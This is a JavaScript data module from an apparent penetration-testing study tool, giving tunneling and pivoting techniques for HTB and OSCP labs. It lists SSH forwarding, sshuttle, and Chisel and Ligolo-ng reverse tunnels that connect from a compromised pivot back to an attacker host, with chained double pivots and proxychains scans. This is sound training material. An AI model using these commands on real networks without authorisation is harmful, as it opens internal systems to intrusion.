// ============================================================
// NullPath Domain — Tunneling & Pivoting
// ============================================================
import { DomainId, AttackPhase, Difficulty, HTBFrequency } from '../schema.js';

export const domainData = {
  id: DomainId.TUNNELING,
  name: 'Tunneling & Pivoting',
  tagline: 'Reach the unreachable — port forwarding, SOCKS, and double pivots.',
  overview: {
    description: 'Tunneling and pivoting routes traffic through compromised hosts to reach internal networks. Essential in multi-host environments. Key tools: Chisel, Ligolo-ng, SSH tunneling, Proxychains.',
    whyItMatters: [
      'Required when internal hosts are behind the compromised machine',
      'Essential for HTB ProLabs, Endgame, and OSCP multi-host scenarios',
      'Chisel and Ligolo-ng simplified what used to be complex SSH tunneling',
      'Real-world engagements almost always require pivoting to reach DC',
    ],
    prerequisites: ['TCP/IP networking', 'SOCKS proxy concepts', 'Port forwarding basics', 'SSH authentication'],
    osFrequency: { htb: HTBFrequency.OCCASIONAL, oscp: HTBFrequency.COMMON, realWorld: HTBFrequency.COMMON },
  },
  attackSurface: {
    entryPoints: [
      { name: 'SSH (22)', description: 'Local, remote, and dynamic (SOCKS) port forwarding.', phase: AttackPhase.LATERAL },
      { name: 'Chisel', description: 'HTTP tunnel. Client on pivot, server on attacker. SOCKS5 support.', phase: AttackPhase.LATERAL },
      { name: 'Ligolo-ng', description: 'TUN interface routing entire subnets through pivot.', phase: AttackPhase.LATERAL },
    ],
    commonMisconfigurations: [
      'Firewall allows outbound HTTP from compromised host',
      'SSH server allows TCP forwarding (default)',
      'Internal network has no segmentation',
    ],
  },
  techniques: [
    {
      id: 'ssh-tunneling', name: 'SSH Port Forwarding', phase: AttackPhase.LATERAL, difficulty: Difficulty.BEGINNER,
      description: 'Use SSH built-in tunneling: local (-L), remote (-R), dynamic SOCKS (-D).',
      steps: [
        { command: 'ssh -L 8080:internal:80 user@pivot', description: 'Local forward: access internal:80 via localhost:8080' },
        { command: 'ssh -R 4444:localhost:4444 user@pivot', description: 'Remote forward: expose attacker port through pivot' },
        { command: 'ssh -D 1080 user@pivot', description: 'Dynamic SOCKS proxy' },
        { command: 'proxychains nmap -sT -Pn internal-host', description: 'Route tools through SOCKS' },
      ],
      tools: ['ssh-tunneling', 'proxychains'], relatedFindings: [], htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'chisel-tunnel', name: 'Chisel Tunneling', phase: AttackPhase.LATERAL, difficulty: Difficulty.BEGINNER,
      description: 'HTTP-based tunnels that work through firewalls. Go-to when SSH unavailable.',
      steps: [
        { command: 'chisel server -p 8000 --reverse', description: 'Start server on attacker' },
        { command: './chisel client {attacker}:8000 R:socks', description: 'On pivot: create reverse SOCKS proxy' },
        { command: 'proxychains nmap -sT -Pn {internal}', description: 'Route through SOCKS' },
      ],
      tools: ['chisel', 'proxychains'], relatedFindings: [], htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'ligolo-tunnel', name: 'Ligolo-ng Tunneling', phase: AttackPhase.LATERAL, difficulty: Difficulty.INTERMEDIATE,
      description: 'TUN interface routing entire subnets. No proxychains needed.',
      steps: [
        { command: 'sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up', description: 'Create TUN on attacker' },
        { command: './proxy -selfcert', description: 'Start Ligolo proxy' },
        { command: './agent -connect {attacker}:11601 -ignore-cert', description: 'On pivot: connect agent' },
        { command: 'sudo ip route add 10.10.10.0/24 dev ligolo', description: 'Add route for internal subnet' },
      ],
      tools: ['ligolo-ng'], relatedFindings: [], htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'double-pivot', name: 'Double Pivot (Multi-Hop)', phase: AttackPhase.LATERAL, difficulty: Difficulty.ADVANCED,
      description: 'Chain tunnels: attacker → host1 → host2 → host3.',
      steps: [
        { command: 'chisel server -p 8000 --reverse', description: 'Attacker: first Chisel server' },
        { command: './chisel client {attacker}:8000 R:socks', description: 'Host1: first SOCKS' },
        { command: 'proxychains ./chisel client host1:9000 R:1081:socks', description: 'Host2: second SOCKS (chained)' },
      ],
      tools: ['chisel', 'ligolo-ng', 'proxychains'], relatedFindings: [], htbFrequency: HTBFrequency.RARE,
    },
    {
      id: 'sshuttle-vpn', name: 'sshuttle (SSH VPN)', phase: AttackPhase.LATERAL, difficulty: Difficulty.BEGINNER,
      description: 'Transparent VPN over SSH. Routes IP-level traffic, no proxychains needed.',
      steps: [
        { command: 'sshuttle -r user@pivot 10.10.10.0/24', description: 'Route subnet through pivot' },
        { command: 'nmap -sT -Pn 10.10.10.5', description: 'Scan directly (no proxychains)' },
      ],
      tools: ['sshuttle', 'ssh-tunneling'], relatedFindings: [], htbFrequency: HTBFrequency.OCCASIONAL,
    },
  ],
  decisionTree: {
    root: 'How will you reach the internal network?',
    nodes: [
      { id: 'ssh', question: 'Have SSH access?', children: [
        { label: 'Single port → SSH -L', technique: 'ssh-tunneling' },
        { label: 'Multiple ports → SSH -D (SOCKS)', technique: 'ssh-tunneling' },
        { label: 'Full subnet → sshuttle', technique: 'sshuttle-vpn' },
      ]},
      { id: 'no-ssh', question: 'No SSH, HTTP outbound?', children: [
        { label: 'SOCKS → Chisel reverse', technique: 'chisel-tunnel' },
        { label: 'Full subnet → Ligolo-ng', technique: 'ligolo-tunnel' },
      ]},
      { id: 'multi', question: '2+ hops deep?', children: [
        { label: 'Chain tunnels', technique: 'double-pivot' },
      ]},
    ],
  },
  tools: ['chisel', 'ligolo-ng', 'proxychains', 'sshuttle', 'ssh-tunneling'],
  relatedTechnologies: ['ssh'],
  seeAlso: {
    domains: ['active-directory-domain'],
    externalLinks: [
      { name: 'Chisel GitHub', url: 'https://github.com/jpillora/chisel' },
      { name: 'Ligolo-ng GitHub', url: 'https://github.com/nicocha30/ligolo-ng' },
      { name: 'HackTricks — Pivoting', url: 'https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding' },
    ],
  },
};

export default domainData;
